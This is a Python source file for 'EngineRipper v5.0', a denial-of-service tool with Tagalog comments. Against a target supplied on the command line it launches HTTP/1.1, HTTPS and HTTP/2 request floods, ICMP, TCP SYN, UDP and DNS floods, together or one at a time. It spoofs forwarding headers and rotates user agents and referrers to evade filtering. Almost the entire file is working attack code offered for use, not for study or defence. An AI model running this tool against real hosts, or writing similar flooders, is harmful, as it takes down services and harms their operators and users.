#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
EngineRipper v5.0 — ALL-IN-ONE
HTTP/1.1 + HTTPS + HTTP/2 + PING + TCP + UDP + DNS
sabay-sabay sa isang command, walang sudo (may auto-fallback)
"""

import sys, time, ssl, random, string, asyncio, argparse, socket, os, struct, threading
from concurrent.futures import ThreadPoolExecutor

try:
    import h2.connection, h2.config
    H2_AVAILABLE = True
except ImportError:
    H2_AVAILABLE = False


# ---------------------------------------------------------------------------
#  POOLS
# ---------------------------------------------------------------------------
REFERS = [
    "https://www.google.com/search?q=", "https://check-host.net/",
    "https://www.facebook.com/", "https://www.youtube.com/",
    "https://www.bing.com/search?q=", "https://r.search.yahoo.com/",
    "https://vk.com/profile.php?redirect=", "https://help.baidu.com/searchResult?keywords=",
    "https://steamcommunity.com/market/search?q=", "https://www.ted.com/search?q=",
    "https://play.google.com/store/search?q=", "https://www.qwant.com/search?q=",
    "https://duckduckgo.com/?q=", "https://www.npmjs.com/search?q=",
    "https://www.pinterest.com/search/?q=", "https://www.yandex.com/yandsearch?text=",
    "https://www.reddit.com/search?q=", "https://www.shodanhq.com/search?q=",
    "https://www.ask.com/web?q=", "https://www.search.com/search?q=",
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:131.0) Gecko/20100101 Firefox/131.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
]


def rand_path(): return "/" + "".join(random.choices(string.ascii_letters + string.digits, k=random.randint(6, 14)))
def rand_ua():   return random.choice(USER_AGENTS)
def rand_ref():  return random.choice(REFERS)
def rand_ip():   return ".".join(str(random.randint(1, 254)) for _ in range(4))


# ---------------------------------------------------------------------------
#  HTTP/1.1 packet
# ---------------------------------------------------------------------------
def build_http1_packet(host, path=None):
    path = path or rand_path()
    headers = [
        f"GET {path} HTTP/1.1", f"Host: {host}",
        f"User-Agent: {rand_ua()}", f"Referer: {rand_ref()}",
        "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language: en-US,en;q=0.9",
        "Accept-Encoding: gzip, deflate, br",
        "Cache-Control: no-cache", "Pragma: no-cache",
        f"X-Forwarded-For: {rand_ip()}", f"CF-Connecting-IP: {rand_ip()}",
        "Connection: close", "", "",
    ]
    return "\r\n".join(headers).encode("utf-8")


# ---------------------------------------------------------------------------
#  HTTP/1.1 flood
# ---------------------------------------------------------------------------
async def flood_http1(host, port, use_tls=False, ctx=None):
    while True:
        try:
            if use_tls:
                reader, writer = await asyncio.open_connection(host, port, ssl=ctx, server_hostname=host)
            else:
                reader, writer = await asyncio.open_connection(host, port)
            writer.write(build_http1_packet(host))
            await writer.drain()
            try:
                await asyncio.wait_for(reader.read(256), timeout=1.0)
            except asyncio.TimeoutError:
                pass
            writer.close()
            try: await writer.wait_closed()
            except Exception: pass
        except Exception:
            await asyncio.sleep(0.05)


# ---------------------------------------------------------------------------
#  HTTP/2 flood
# ---------------------------------------------------------------------------
async def flood_http2(host, ctx):
    if not H2_AVAILABLE:
        await flood_http1(host, 443, use_tls=True, ctx=ctx)
        return
    while True:
        try:
            reader, writer = await asyncio.open_connection(host, 443, ssl=ctx, server_hostname=host)
            cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
            conn = h2.connection.H2Connection(config=cfg)
            conn.initiate_connection()
            writer.write(conn.data_to_send())
            await writer.drain()
            for stream_id in range(1, 20, 2):
                try:
                    headers = [
                        (":method", "GET"), (":path", rand_path()),
                        (":scheme", "https"), (":authority", host),
                        ("user-agent", rand_ua()), ("referer", rand_ref()),
                        ("accept", "text/html,application/xhtml+xml,*/*;q=0.8"),
                        ("accept-encoding", "gzip, deflate, br"),
                        ("x-forwarded-for", rand_ip()),
                    ]
                    conn.send_headers(stream_id, headers, end_stream=True)
                    writer.write(conn.data_to_send())
                    await writer.drain()
                except Exception:
                    break
            await asyncio.sleep(0.1)
            writer.close()
            try: await writer.wait_closed()
            except Exception: pass
        except Exception:
            await asyncio.sleep(0.05)


# ---------------------------------------------------------------------------
#  ICMP PING
# ---------------------------------------------------------------------------
def _checksum(data):
    if len(data) % 2: data += b"\x00"
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i] << 8) + data[i + 1]
    s = (s >> 16) + (s & 0xffff); s += s >> 16
    return ~s & 0xffff


def build_icmp_echo(seq):
    ident = os.getpid() & 0xffff
    payload = os.urandom(random.choice([56, 120, 512, 1024, 1400]))
    header = struct.pack("!BBHHH", 8, 0, 0, ident, seq)
    cs = _checksum(header + payload)
    header = struct.pack("!BBHHH", 8, 0, cs, ident, seq)
    return header + payload


def flood_ping(ip, end_evt):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    except PermissionError:
        # fallback — system ping
        while not end_evt.is_set():
            os.system(f"ping -c 1 -W 1 {ip} > /dev/null 2>&1")
        return
    seq = 1
    while not end_evt.is_set():
        try:
            s.sendto(build_icmp_echo(seq & 0xffff), (ip, 0))
            seq += 1
        except Exception:
            pass
    s.close()


# ---------------------------------------------------------------------------
#  TCP SYN flood
# ---------------------------------------------------------------------------
def flood_tcp(ip, port, end_evt):
    try:
        rs = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
    except PermissionError:
        # fallback — connect flood
        while not end_evt.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.setblocking(False); s.settimeout(0.5)
                s.connect((ip, int(port)))
                s.sendall(b"\x00" * random.randint(16, 128))
                s.close()
            except Exception:
                pass
        return

    dport = int(port); src_ip = socket.inet_aton(ip)

    def mk_syn(src_port, seq):
        header = struct.pack("!HHIIBBHHH", src_port, dport, seq, 0, (5 << 4), 0x02, 65535, 0, 0)
        pseudo = struct.pack("!4s4sBBH", src_ip, src_ip, 0, socket.IPPROTO_TCP, len(header))
        cs = _checksum(pseudo + header)
        return struct.pack("!HHIIBBHHH", src_port, dport, seq, 0, (5 << 4), 0x02, 65535, cs, 0)

    seq = random.randint(1, 0xffffffff)
    while not end_evt.is_set():
        try:
            rs.sendto(mk_syn(random.randint(1024, 65535), seq), (ip, dport))
            seq = (seq + 64000) & 0xffffffff
        except Exception:
            pass
    rs.close()


# ---------------------------------------------------------------------------
#  UDP flood
# ---------------------------------------------------------------------------
def flood_udp(ip, port, end_evt):
    dport = int(port)
    while not end_evt.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(0.3)
            payload = os.urandom(random.choice([128, 512, 1024, 1400, 1472]))
            for _ in range(50):
                s.sendto(payload, (ip, dport))
            s.close()
        except Exception:
            pass


# ---------------------------------------------------------------------------
#  DNS flood
# ---------------------------------------------------------------------------
def build_dns_query(domain):
    txid = random.randint(0, 0xffff)
    header = struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0)
    qname = b"".join(bytes([len(p)]) + p.encode() for p in domain.split(".")) + b"\x00"
    return header + qname + struct.pack("!HH", 1, 1)


def flood_dns(dns_server, end_evt, qname="google.com"):
    while not end_evt.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.settimeout(0.3)
            sub = "".join(random.choices(string.ascii_lowercase + string.digits, k=12))
            q = build_dns_query(f"{sub}.{qname}")
            for _ in range(20):
                s.sendto(q, (dns_server, 53))
            s.close()
        except Exception:
            pass


# ---------------------------------------------------------------------------
#  Async HTTP runner
# ---------------------------------------------------------------------------
async def run_http(method, host, port, workers):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    tasks = []
    if method in ("http1", "all"):
        n = workers if method == "http1" else max(1, workers // 3)
        tasks += [asyncio.create_task(flood_http1(host, port)) for _ in range(n)]
    if method in ("https1", "all"):
        n = workers if method == "https1" else max(1, workers // 3)
        tasks += [asyncio.create_task(flood_http1(host, 443, use_tls=True, ctx=ctx)) for _ in range(n)]
    if method in ("http2", "mixed", "all"):
        n = workers if method != "all" else max(1, workers // 3)
        tasks += [asyncio.create_task(flood_http2(host, ctx)) for _ in range(n)]

    started = time.time()
    while tasks:
        done, pending = await asyncio.wait(tasks, timeout=0.5)
        for d in done: tasks.remove(d)
        print(f"\033[92m[HTTP] {time.time()-started:.1f}s  workers={len(pending)}\033[0m", end="\r")


# ---------------------------------------------------------------------------
#  Threaded L4 runner
# ---------------------------------------------------------------------------
def run_l4(kind, host, port, workers, end_evt):
    def worker():
        if kind == "ping": flood_ping(host, end_evt)
        elif kind == "tcp": flood_tcp(host, port, end_evt)
        elif kind == "udp": flood_udp(host, port, end_evt)
        elif kind == "dns": flood_dns(host, end_evt)

    for _ in range(workers):
        threading.Thread(target=worker, daemon=True).start()


# ---------------------------------------------------------------------------
#  ALL-IN-ONE runner
# ---------------------------------------------------------------------------
async def run_all(host, port, workers):
    end_evt = threading.Event()
    per = max(1, workers // 6)

    # L4 sa background threads
    run_l4("ping", host, 0, per, end_evt)
    run_l4("tcp",  host, port, per, end_evt)
    run_l4("udp",  host, port, per, end_evt)
    run_l4("dns",  host, 53, per, end_evt)  # DNS flood sa target (port 53)

    started = time.time()
    try:
        # HTTP/1.1 + HTTPS + HTTP/2 sa asyncio
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        tasks = []
        tasks += [asyncio.create_task(flood_http1(host, port)) for _ in range(per)]
        tasks += [asyncio.create_task(flood_http1(host, 443, use_tls=True, ctx=ctx)) for _ in range(per)]
        tasks += [asyncio.create_task(flood_http2(host, ctx)) for _ in range(per)]

        while tasks:
            done, pending = await asyncio.wait(tasks, timeout=0.5)
            for d in done: tasks.remove(d)
            print(f"\033[92m[ALL] {time.time()-started:.1f}s  http_workers={len(pending)}  l4={per*4}\033[0m", end="\r")
    except KeyboardInterrupt:
        end_evt.set()
        print("\n\033[93m[!] stopped\033[0m")


# ---------------------------------------------------------------------------
#  CLI
# ---------------------------------------------------------------------------
def parse_args():
    p = argparse.ArgumentParser(prog="dripper.py")
    p.add_argument("-s", "--server", required=True, help="Target IP o hostname")
    p.add_argument("-p", "--port", type=int, default=80)
    p.add_argument("-t", "--turbo", type=int, default=300, help="total workers (hatiin sa 6 method)")
    p.add_argument("-m", "--method",
                   choices=["all","http1","https1","http2","mixed","ping","tcp","udp","dns"],
                   default="all")
    return p.parse_args()


async def main():
    args = parse_args()
    print(f"[*] target : {args.server}:{args.port}")
    print(f"[*] method : {args.method}")
    print(f"[*] workers: {args.turbo}")
    print("-" * 60)

    if args.method == "all":
        await run_all(args.server, args.port, args.turbo)
    elif args.method in ("ping", "tcp", "udp", "dns"):
        end_evt = threading.Event()
        run_l4(args.method, args.server, args.port, args.turbo, end_evt)
        started = time.time()
        try:
            while True:
                print(f"\033[92m[{args.method.upper()}] {time.time()-started:.1f}s  workers={args.turbo}\033[0m", end="\r")
                time.sleep(0.5)
        except KeyboardInterrupt:
            end_evt.set()
    else:
        await run_http(args.method, args.server, args.port, args.turbo)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        sys.exit(0)